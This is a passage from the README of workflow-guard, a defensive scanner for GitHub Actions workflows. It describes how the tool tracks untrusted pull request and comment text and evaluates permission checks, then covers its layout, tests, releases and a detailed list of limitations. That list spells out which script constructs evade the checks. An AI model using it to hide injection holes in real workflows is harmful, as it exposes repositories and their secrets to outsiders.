  a no, or a job after a needed job that fails (or is skipped) for a stranger, the `if:` is
  evaluated with `success()` false, `failure()` true after a failure (false after a skip when
  nothing else ran before it, otherwise unknown), `cancelled()` unknown (another comment can
  cancel the run through `concurrency:`), `always()` true and `needs.<job>.result` set for
  every needed job that doesn't succeed for a stranger (so `needs.a.result == 'success' ||
  needs.b.result == 'success'` is false when `a` checks and `b` only runs on
  `workflow_dispatch`); a skipped job's outputs are empty.
- WG010 runs a bash `run:` script **on paper** (`shell.py`) when it looks at who commented:
  once for each association that can't write, with the variables set as for an `if:` (the
  association, a stranger's login, `issue_comment` for `github.event_name`) and everything else
  unknown. It follows `if`/`elif`/`else`, `case` (glob patterns), `&&`/`||`/`!`, `[ ]`/`test`/
  `[[ ]]` (`=`, `==`, `!=`, `=~`, `-z`, `-n`, `-a`, `-o`), assignments, `exit` and `set -e`
  (GitHub's bash runs with `-e`, so a failing test alone on a line ends the script, but not in a
  condition, a negated command or the middle of a `&&`/`||` list). A test it can't decide goes
  both ways; the script is a check only if every path exits non-zero. Functions
  (`name() { ...; }`, `function name { ...; }`) run where they're called, with `$1`... from the
  call (empty at the top: GitHub passes no arguments), `local` variables put back afterwards and
  `return`; `{ ...; }` groups run in place; redirections after them are skipped. Inside a
  function or group called in a condition, negated or before the last command of a `&&`/`||`
  list, `-e` doesn't act (bash's rule). Loops: `for x in a b c` runs the body once per word;
  over words it can't count (`$LIST`, `$(...)`, a glob, a value with spaces) and for
  `while`/`until` the body runs round after round from every state the last round left, until
  no new state turns up (at most 8 rounds, else unknown); `break` and `continue` end a round,
  `done < file` is fine. Commands that set variables are followed: `read` (unknown values),
  `export`/`declare`/`readonly NAME=value`, `unset`, `printf -v`, `mapfile`/`readarray`
  (an unknown array), `x+=text`, and `NAME=value command` prefixes. Arrays: `a=(x y)` (also
  over several lines, after `declare -a` or `local -a`), `a+=(z)`, `"${a[@]}"` (its elements,
  in a `for` too), `${a[*]}`, `${a[N]}`, `${#a[@]}`; `$a` is the first element. `<(cmd)` and
  `>(cmd)` are a file with unknown contents; `(( expr ))` has an unknown status and, when it
  assigns, makes its variables unknown. `eval`, `source`, `shift`, `let`, `getopts`, associative
  arrays, subshells, background jobs and heredocs make it unknown (not a check). Only steps whose shell
  is bash or sh (the default, except on a Windows runner) and whose `if:` is true for everyone
  are looked at.
- A bash script that asks the **permission API** about the commenter is run on paper too:
  `P=$(gh api .../collaborators/$USER/permission --jq .permission)` gives a stranger `none` or
  `read`, or the call fails (a 404), which ends the script under `-e` or takes the `else` of
  `if P=$(...)`; `|| echo X` gives `X` (maybe after gh's error text); without `--jq`/`| jq` the
  answer is JSON, equal to no word; `gh api ... | grep -q[EiwxFs] PATTERN` is followed as well.
  The user has to be the commenter (`${{ github.actor }}`, `$GITHUB_ACTOR`, a step `env:` set
  from the comment). Then the step fails on a no only if every path exits; a script that exits
  only when the call fails just reports. The call may sit in a function: `P=$(perm "$USER")`
  runs `perm` in a subshell and keeps what it prints (`echo`, `printf '%s'`, the answer on a
  line; a failed call prints its error body or nothing; `>&2` and `> file` print nothing,
  other commands something unknown), and `gh "$@"` in a wrapper (`gh_retry api
  .../permission`, with retries) is the call its caller wrote. Scripts it can't follow
  (`eval`, a heredoc, `exit` inside `$(...)`, another user, another jq filter) are still
  judged from their text (`core.setFailed`, `throw`, `exit 1`, `grep -q`).
- An `actions/github-script` step is run on paper too (`jscript.py`), for a stranger:
  `context.actor` and the commenter's login are a stranger, `author_association` each
  association that can't write, `context.eventName` is `issue_comment`, the rest of `context`
  unknown. `getCollaboratorPermissionLevel` about the stranger answers `permission`/`role_name`
  `none` or `read` (`user.permissions` all false but `pull`) or throws a 404 (an error with
  `status` and `response.status` 404, which `catch (e)` and `.catch(e => ...)` get, so
  `if (e.status === 404) core.setFailed(...)` is followed); any other call answers something
  unknown and may throw something unknown. `throw x` and `Promise.reject(x)` throw `x`. It follows `const`/`let` (with object and array
  patterns: `{ a: { b } = {}, ...rest }`, `[a, , b = 1, ...rest]`), assignments, `if`/`else`, `return`, `throw`, `try`/`catch`/`finally`,
  `core.setFailed`, `core.setOutput`, `process.exit`, `!`, `&&`, `||`, `??`, `? :`, `===`,
  `+`, template strings, `.includes`, `.toLowerCase` and the like, and `${{ }}` pasted into the
  script. The step fails on a no if every path fails; otherwise its outputs are what it really
  writes (`core.setOutput`, and `result` from `return`: JSON unless `result-encoding: string`,
  so `return false` is the text `false`, which is true in an `if:`). A github-script that looks
  at who commented without the API (`if (author_association !== 'OWNER') core.setFailed(...)`)
  is a check the same way. Functions (`function f(a, b = 1)`, `async function`, arrow
  functions) run where they're called, with their own parameters and declarations and the names
  in sight where they were written: a name hidden at the call changes nothing, and a function
  returned from another one (`const is = want => got => got === want`) or kept in a loop has the
  names of that call or round. Writing a `const`, or using a `let`/`const` before its
  declaration ran, throws;
  `.some`/`.every`/`.find`/`.findIndex`/`.filter`/`.map`/`.forEach` call their callback for each
  element of a known list (on an unknown one: zero or one call, and an unknown result);
  `for (const x of list)` runs once per element of a known list, and round after round on an
  unknown one until nothing new turns up; `new Map()`/`new Set()` with `has`/`get`/`set`/`add`
  (a stranger's login as a key may be another stranger's), and their entries in `for...of`;
  parameter patterns and rest parameters; `Promise.all([...])` (the list of answers) and
  `Object.keys`/`values`/`entries`. Promises: `.then(ok, fail)`, `.catch(fail)` and
  `.finally(fn)` run their handler on the outcome, and `Promise.allSettled([...])` gives each
  call's `{ status, value }` or `{ status, reason }`, so a 404 that `.catch(() => null)`
  swallows doesn't fail the step (and the `null` is followed). An API call, `Promise.reject` and
  an `async` function reject where they would throw; a throw in their arguments or in a function
  that isn't `async` comes first, and `.catch()` doesn't see it. A promise kept in a name
  (`const p = github.rest...(...)`, or `let p` and later `p = github.rest...(...)`, or a
  `.then` chain, a `Promise` call or an `async` function's call; `p = p.catch(...)` too)
  settles where it's made and throws, or is handled, where it's used (what an `async` function
  or a handler does after its first `await` runs later, so what it writes, and what it reads that
  may still change, is unknown, except in the script's last statement):
  `await p`, `p.catch(...)`, `Promise.all([p, q])`, `Promise.allSettled([p])` and `return p`
  (github-script awaits what the script returns); the same in an object's property
  (`state.p = github.rest...(...)`, then `await state.p`). A write to a property of an object
  of the script's own (`result.allowed = ...`, `o['x'] = v`, `o.a.b = v`) changes that
  property; when the object may be seen through something else (another name, a parameter,
  an array, another object, a Map or Set, a promise), or the key isn't a known string, every
  name that can see it becomes unknown, and a write to `context`, `github` or the like makes
  that name unknown. Arrays of the script's own change the same way: `push`/`unshift` (the
  new length), `pop`/`shift` (the element taken out) and `a[i] = v` up to the array's end;
  `delete o.x` takes the key out of a plain object. `splice`, `sort`, `reverse`, `fill` and
  `Object.assign(o, ...)` make every name that sees what they change unknown. A Map or a Set
  changes the same way (`set`, `add`, `delete`, `clear`). `core.group(name, fn)` runs `fn`. What
  a call that isn't followed is given isn't known any more: a function may run at any time and
  any number of times, so what it writes is unknown from there on, and an object may change. A
  name nothing declares may throw when it's read. A file of the repository the script
  `require`s (`require('./.github/scripts/check.js')`, `.js` added when the path has none, or
  `` require(`${process.env.GITHUB_WORKSPACE}/...`) ``) is read from the repository being
  checked and followed: its top level runs with its own `module`/`exports`, and what it exports
  (`module.exports = async ({ github, context, core }) => {...}`, `exports.check = ...`,
  `module.exports = { check }`) is what `require` gives; its functions see the file's own names,
  what they write there stays for the next call, and they `require` from its folder. Only files inside the repository are read (at most 256 kB
  each). `while (...)` and `for (init; test; update)` loops run round after round while the
  test may hold (a counter `i < 3` exactly three times; a name that keeps changing, like the
  counter of a long or unknown loop, becomes unknown after 8 values), with `++`/`--` and `<`,
  `<=`, `>`, `>=` on numbers and strings. A `const`/`let` declared in a block, a branch, a
  loop's head or body, or `try`/`catch`/`finally`, and the `catch (e)` name, belong to that
  block: they don't change a name of the same spelling outside it. `switch` starts at
  the first case that may be equal (`default` when none is) and falls through until a `break`;
  `for await (const page of github.paginate.iterator(...))` runs like any loop over an unknown
  list and may throw in every round. `do...while`, `for...in`, classes,
  recursion and a default
  that may throw or change something make the script unknown: then the text decides, as
  before (the step's own text: a `throw` somewhere in a required file doesn't count).
- A step that never runs for a stranger (its `if:` checks who commented, or a permission step's
  answer) writes no outputs, so a job output carrying one of its outputs is empty for them.
- WG010 reads what a bash script **writes to `$GITHUB_OUTPUT`** (`shell.script_outputs`):
  `echo "name=value" >> "$GITHUB_OUTPUT"` (`-n`/`-e` aside), `printf 'name=%s\n' "$x"`,
  `printf '%s\n' "name=$x"`, and `echo` inside `{ ...; } >> "$GITHUB_OUTPUT"`, on every path where
  the script succeeds (an `exit 0` ends a path early). A script that looks at who commented
  (`${{ }}`, its `env:`, `$GITHUB_ACTOR`, the permission API) and writes something is a step
  that only reports: an `if:` on `steps.<id>.outputs.<name>` is evaluated with each set of
  outputs it can write for a stranger (an output it doesn't write is empty). Any other mention
  of `$GITHUB_OUTPUT` (`tee`, a copy in a variable, `name<<EOF`, a redirected `if`) makes the
  outputs unknown, and so does `continue-on-error`. For a script that asks the permission API,
  an output it can't work out falls back to the answers above.
- `a || b` with `a` unknown and `b` truthy is truthy as a condition, but its value is unknown
  (it may be `a`): compared, passed to a function or put into text (`env:`, job outputs) it is
  unknown, not `true`.
- A step that asks for the commenter's permission isn't reported for the secrets it uses
  itself: it needs a token to ask the API. The steps after it are what it guards.
- WG010 knows what some actions answer (`_ACTION_ANSWERS` in `rules.py`, from the action's
  source): `actions-cool/check-user-permission` always sets `user-permission` (`none` or `read`
  for a stranger), and `require-result` (`false`) when `require:` is given. For those outputs
  only these answers are tried, so `require-result != 'false'` and `== 'false'` then `exit 1`
  are checks. Every other output can also be empty, `false`, `none` or `read`.
- WG004 also follows untrusted values on a **detour** (`taint.py`). The steps of each job are
  walked in order, like the runner does, keeping track of which values are *tainted*:
  `env:` at workflow, job and step level (a clean value at a lower level removes the taint),
  `NAME=value >> $GITHUB_ENV` (later steps), `name=value >> $GITHUB_OUTPUT` in a step with an
  `id` (`steps.<id>.outputs.<name>`), and job `outputs:` (`needs.<job>.outputs.<name>`, in any
  job order). A value is tainted if an expression in it is, or, in a script, if it uses a
  shell variable holding a tainted value. The message spells the detour out:

  ```
  'steps.meta.outputs.title' carries 'github.event.pull_request.title', which outsiders can set
  (via env.TITLE (step 'meta') -> steps.meta.outputs.title) and is pasted into a script; ...
  ```

  `"$TITLE"` in the script stays fine: the shell reads the variable, nothing is pasted.
- **Local reusable workflows** (`calls.py`): all files are loaded before any is checked, and
  every job with `uses: ./.github/workflows/<file>.yml` links the caller to that file. The
  caller's `with:` values are read like any other value (direct `${{ }}`, `needs.*.outputs`,
  its own `inputs.*` when it is reusable too), and the called workflow's `inputs.<name>` then
  carries the worst of what its callers pass. The finding's detour shows that caller; every
  other caller that also passes untrusted text is listed at the end of the message
  (`other callers pass untrusted text too: with.title in .github/workflows/issues.yml (job
  'label') ('github.event.issue.title'); ...`), so all of them can be fixed at once. Callers
  passing clean values aren't listed. A chain of reusable workflows is linked caller first. With no caller among the checked files, inputs stay medium, except `type: boolean`
  and `type: number`, which can't carry text; `workflow_dispatch` inputs are trusted (only
  people with write access can start a run):

  ```
  .github/workflows/label.yml:12:14: WG004 [high] 'inputs.title' carries
  'github.event.pull_request.title', which outsiders can set (via with.title in
  .github/workflows/triage.yml (job 'label')) and is pasted into a script; ...
  ```
- **Local actions** are linked the same way: a step with `uses: ./.github/actions/<name>` (or
  `uses: ./` for an `action.yml` at the repository root) is a caller of that folder's
  `action.yml`/`action.yaml`. Its `with:` values are read with what is tainted at that step,
  so `env:` (the step's own too) and earlier step outputs count. Composite actions that run
  other local actions, and reusable workflows that run local actions, chain like above. The
  hop names the caller's line:

  ```
  .github/actions/comment/action.yml:9:12: WG004 [high] 'inputs.body' carries
  'github.event.comment.body', which outsiders can set (via env.BODY (step 1 of job 'reply')
  -> with.body in .github/workflows/reply.yml:7) and is pasted into a script; ...
  ```
- **Outputs come back** too. After a step with an `id` that runs a local action, its
  `steps.<id>.outputs.*` carry what the action's `outputs.<name>.value` carries; after a job
  that calls a local reusable workflow, `needs.<job>.outputs.*` carry what its
  `on.workflow_call.outputs.<name>.value` carries (usually `${{ jobs.<job>.outputs.<x> }}`).
  Each call is worked out with its own `with:` values, so a clean call doesn't inherit the
  title another call passed to the same action. An action that reads the event itself works
  too:

  ```
  .github/workflows/label.yml:9:14: WG004 [high] 'steps.meta.outputs.title' carries
  'github.event.pull_request.title', which outsiders can set (via env.TITLE (step 'meta') ->
  steps.meta.outputs.title -> outputs.title of .github/actions/pr-meta/action.yml ->
  steps.meta.outputs.title) and is pasted into a script; ...
  ```
- The writes themselves are read by `writes.py`: single `>> $GITHUB_*` lines, `{ ... } >>`
  groups (on one line or several), `cat <<EOF >> $GITHUB_*` shell heredocs, and multi-line
  values (`name<<DELIM`, the lines, `DELIM`), also when every line has its own `>>`. In
  `actions/github-script`, `core.setOutput`, `core.exportVariable` and `core.addPath` count
  too, with `context.payload.*` read as `github.event.*` and `process.env.NAME` as the variable.
  For `run: |` blocks the line of the expression itself is reported, not the `run:` line.
- `--format github` prints [workflow commands](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-commands).
  Messages and properties are percent-encoded the way the runner expects (`%`, `\r`, `\n`, and
  in properties also `:` and `,`), so a file name or value with a line break can't end the
  annotation and start a different command on the next line.

```
src/workflow_guard/
  compose.py   text to YAML nodes: libyaml, or the Python parser where they may differ
  workflow.py  loading workflows and actions, node helpers, jobs/steps/triggers, inline ignores
  rules.py     the eight rules
  expressions.py  ${{ }} lexer and context paths (used by WG004 and WG005)
  conditions.py   if: parser and three-valued evaluator (WG010: who does the check let in?)
  shell.py     a small bash evaluator (WG010: does a run: script exit for strangers? what
               does it write to $GITHUB_OUTPUT? the commenter's association, login and
               permission API answer)
  jscript.py   a small JavaScript evaluator for actions/github-script (WG010: the same
               questions for core.setFailed, throw, core.setOutput and return)
  taint.py     WG004/WG007's tracker: untrusted values through env:, $GITHUB_*, job outputs
  calls.py     local reusable workflows and actions: what callers pass into each input
  project.py   the files checked together; which file a uses: ./... runs
  runs.py      a run written out: the steps of local actions and the jobs of called workflows in place (WG011)
  cache.py     which steps restore a cache, and which publish (WG011)
  writes.py    what a script or github-script writes to $GITHUB_OUTPUT / ENV / PATH
  scripts.py   where a step's script text is: run:, github-script, actions that run an input
  config.py    .github/workflow-guard.yml: finding, reading and checking the settings file
  fix.py       --fix for WG001: GitHubResolver (API lookups), pin_actions (text edits), comment style
  permissions.py  WG002/WG003: which permissions a job needs, followed through its steps
  token_uses.py   what actions and gh commands do with the token
  token_commands.py  what the commands of a script do with it
  api.py       the permission of each REST call (generated by scripts/api_permissions.py)
  grant.py     --fix for WG002 and WG003: the permissions written into the file
  repair.py    --fix for WG004, WG006, WG008: names, edits in the YAML text, checking the result
  quoting.py   where a ${{ }} stands in a bash script or a github-script, and how a variable goes there
  flow.py      whether a value in a bash variable can still run as code
  sarif.py     --format sarif: rules, results, fingerprints, notifications
  annotations.py --format github: workflow commands, with GitHub's escaping
  explain.py   --explain: the examples, and the README's rule table
  console.py   escapes what an output can't show
  model.py     Finding, Severity
  cli.py       arguments, file discovery, text/JSON/SARIF/GitHub output, exit codes
action.yml     the composite GitHub Action
scripts/release_check.py  the Release check workflow's script (versions, tags, releases, changelog)
scripts/api_permissions.py  makes src/workflow_guard/api.py from GitHub's and Octokit's public files
scripts/differential.py   random github-scripts run in Node (differential.js) and in jscript.py:
               where the two differ
scripts/differential_fix.py  random bash and github-scripts run before and after --fix, with harmless
               and with hostile values
scripts/release_notes.py  CHANGELOG.md <-> GitHub Release notes (notes, title, sync)
.pre-commit-hooks.yaml  the pre-commit hook
tests/         pytest: rules, CLI, SARIF, annotations, action.yml and the hook, and --fix
               (with a local HTTP server standing in for GitHub); test_jscript_node.py compares
               jscript.py with Node (skipped without Node); fixtures/ holds an unsafe workflow
```

## Tests

```bash
pytest -q                                   # with Node on the PATH it also runs 1,500 random scripts
python scripts/differential.py --seed 7     # 20,000 more, by hand (a few minutes)
python scripts/differential_fix.py --count 3000   # scripts before and after --fix, in bash
ruff check . && ruff format --check .
```

CI runs them on Python 3.10, 3.12 and 3.14, and then runs workflow-guard on this repository's own
workflow, which pins its actions to commit SHAs. The `action` job runs `action.yml` itself on
Ubuntu and Windows.

## Releasing

1. In the pull request: bump the version in `pyproject.toml` and
   `src/workflow_guard/__init__.py`, and add its section at the top of
   [CHANGELOG.md](CHANGELOG.md): `## vX.Y.Z — Title`, then the release notes (headings start at
   `###`; the date can wait).
2. Merge, then tag the merge commit and push the tag: `git tag -a vX.Y.Z <sha>`,
   `git push origin vX.Y.Z`.
3. Publish the GitHub Release from that section:

   ```bash
   gh release create vX.Y.Z --verify-tag \
     --title "$(python scripts/release_notes.py title vX.Y.Z)" \
     --notes-file <(python scripts/release_notes.py notes vX.Y.Z)
   ```

The **Release check** workflow (`scripts/release_check.py`, standard library only) runs on pull
requests, pushes to main, `v*` tags and published releases. It fails when the two versions
disagree, when the version is older than the newest tag (a lost bump), when a pushed tag doesn't
match the code, or when an older tag has no release. It also fails when CHANGELOG.md has no
section for the version in the code or for a tag, isn't newest first, or says something else
than the GitHub Release (title or text; headings may be one level apart, and a first heading
that repeats the title is ignored). A missing tag or release for the newest version is a
warning, since that is the normal state between the steps above, and so is a wrong date. Run it
locally with `python scripts/release_check.py --releases` (needs the GitHub CLI). If a release
was edited on GitHub, `python scripts/release_notes.py sync` copies the releases into
CHANGELOG.md.

## Limitations

- The expression reader only extracts property paths; it doesn't evaluate expressions or check
  operator precedence. A computed key (`github.event[matrix.field].title`) can't be resolved,
  so it isn't reported.
- The write reader (`writes.py`) matches common shell patterns; it isn't a shell parser.
  `tee -a $GITHUB_OUTPUT`, writes inside functions or loops, variables holding the file name,
  PowerShell/Python `shell:` steps, and github-script calls spread over several lines aren't
  followed. Neither are outputs of remote actions and reusable workflows (`uses: owner/repo`):
  their `steps.<id>.outputs.*` / `needs.<job>.outputs.*` are trusted. Local ones are followed.
- Inputs of local reusable workflows and local actions are linked to their callers only when
  both files are checked in the same run (the default checks `.github/workflows/`, a root
  `action.yml` and `.github/actions/`). A reusable workflow or action that other repositories
  also use can't see those callers, so a clean local caller hides them. `toJSON(inputs)` isn't
  followed. Remote reusable workflows and actions (`uses: owner/repo/...@sha`) aren't read;
  only files in the repository being checked are.
- `.github/actions` is searched for `action.yml` at any depth, but other places for local
  actions (e.g. `tools/my-action/`) need to be passed as paths.
- The action needs `bash` (all GitHub-hosted runners have it, Windows included) and network
  access to PyPI for PyYAML.
- Not on PyPI or the GitHub Marketplace yet; install from the repository.
- WG004 looks at `run:`, `actions/github-script` and the actions listed under "Actions that run
  a script", plus the ones named with `--script-input`. Other actions can also run an input as
  code; they aren't known.
- WG010 knows the answers of one action's outputs (see How it works); for any other step an
  `if:` on the answer has to be false for an empty answer, `false`, `none` and `read`, so
  `!= 'false'` is reported even where the output is never empty. A script of the repository a
  github-script `require`s is read as it is in the checked folder (the default branch, when the
  checkout before the step has no `ref:`); a path built at run time (`path.join(...)`) or a
  package isn't followed, a file's top level is taken to load without throwing, and a function of
  the file also sees the workflow script's names (where Node would throw a `ReferenceError`).
  A bash check of the
  association only in the forms `shell.py` follows (no `eval` or heredocs). A script that asks the
  permission API and that the evaluator can't follow (a heredoc, `eval`, `$(...)` that doesn't start with a function, a check of another
  user's permission, `env:` from the job or workflow) still counts when it has an `exit 1`
  anywhere (a guess from its text), and so does a github-script with a `do...while` or `for...in` loop, a function statement directly in a `case`, a class or a pattern on the left of an assignment (`core.setFailed`, `throw` or `process.exit(1)` in its text). In a github-script a write past an array's end or to its `length`, `delete` of an array's element, a spread of something unknown and the in-place array methods other than `push`/`unshift`/`pop`/`shift` make the names that see that array unknown; `delete` of a plain name, `++` and `+=` on a computed key (`o[f()]++`), `arguments`, strict mode, `process.exit` in a function and an own `toString`, `toJSON` or `then` make the script unknown, a function statement in a block with the name of a parameter or a `const`/`let` around it makes the script unknown, and so does an export written after its file loaded; `github`, `core`, `exec`, `console` and JavaScript's own functions are taken to leave the objects they're given as they are; an output a helper sets through a `core` passed to code that isn't followed isn't seen; an awaited call that isn't followed is taken to settle at some point; a promise kept in a name that rejects and is never handled isn't taken as failing the step (the step is reported); a function that isn't `async` but returns an API call's promise throws instead of rejecting. A check that may be skipped covers a later step only when that step's `if:` repeats its condition word for word (as parsed); a condition that implies it in another way (`x == 'a'` for `x != 'b'`) isn't seen. A pull request's ref saved
  in a shell variable on one line and fetched on another isn't a checkout. A job output with an unknown part (`${{ github.run_id }}`)
  is unknown as a whole. Whether a script fails on a no is guessed from its text
  (`core.setFailed`, `throw`, `exit 1`, `grep -q`); a script that fails some other way
  (`set -e` with `test`, `[[ ]]` alone on a line) isn't recognised and is reported. `vars.*` and `secrets.*` are trusted as lists of people the owners chose. `cancelled()` is always taken as possible, so a job that only runs when the run is cancelled is reported after a check too. Only `issue_comment` is checked: `pull_request_review_comment` on a fork's pull
  request runs without secrets, like `pull_request`.
- WG009 looks for `actions/checkout`, git/gh commands in `run:` (one line at a time, with
  `\` continuations joined; the head reference must be on the same line as the command) and
  four common ways to download artifacts. Shell variables set inside the script (`SHA=...; git
  checkout $SHA`), other download actions, and what the job does with the files afterwards
  aren't analysed: any later `run:` step after an unpack into the workspace counts.
- WG011 knows a list of actions and commands (`src/workflow_guard/cache.py`) and looks at one job
  and the artifacts it downloads from the jobs it needs. It doesn't know what is in a cache, so a
  cache the published files don't depend on is reported too. `actions/setup-go` without a `go.mod` at
  the root caches nothing and is left out, but only when the whole repository is there to look at.
  A `gh release create` without files counts as notes only. Not seen: a cache named in a bake file, a publish inside a script or
  `npm run release`, inside another repository's action or reusable workflow, or with the API in a github-script;
  an artifact that a job in between downloads, changes and uploads again under another name;
  caches that an action turns on by itself in some projects (`actions/setup-node` with npm in
  `packageManager`, `astral-sh/setup-uv`'s `auto`); a called workflow that asks for
  `cache-mode: write` when only its caller runs for outsiders. An input whose value isn't known
  counts as no cache.
- WG001 doesn't check that a SHA really belongs to the repository's tag (a SHA from a fork works
  on GitHub too).
- `--fix` repairs WG001 to WG004, WG006 and WG008. The other rules need a human decision. The permissions of a job are
  only as good as the table of actions: a new version of one may need others, and what a program does with git's
  credentials is judged by its name and by the text of its file: a compiler or a test runner is trusted not to push. It reads bash the way it is usually written, not all of it, and looks at one
  script at a time: a value written to a data file or passed to another program counts as text, whatever
  that program or a later step does with it. A list of the actions that need the checkout's token can't be complete.
- The SARIF output isn't checked against the JSON schema in CI (it was checked by hand, see
  PROGRESS.md); the tests check the fields GitHub requires.
- The comment style is a heuristic: a `#` after whitespace inside a quoted string counts as a
  comment, and a `.prettierignore` that excludes `.github/` isn't read (use `--comment-spaces`).
- A file that can't be checked (broken YAML, an alias inside its own anchor, aliases that stand for
  over 100,000 values, very deep nesting) is reported and makes the exit code 2; the other files are
  still checked. There is no time limit per file, and a job with thousands of steps is slow.
- `--fix` doesn't look into GitHub Enterprise Server (the API URL is fixed to api.github.com).

## Next steps

See [PROGRESS.md](PROGRESS.md).

## License

MIT
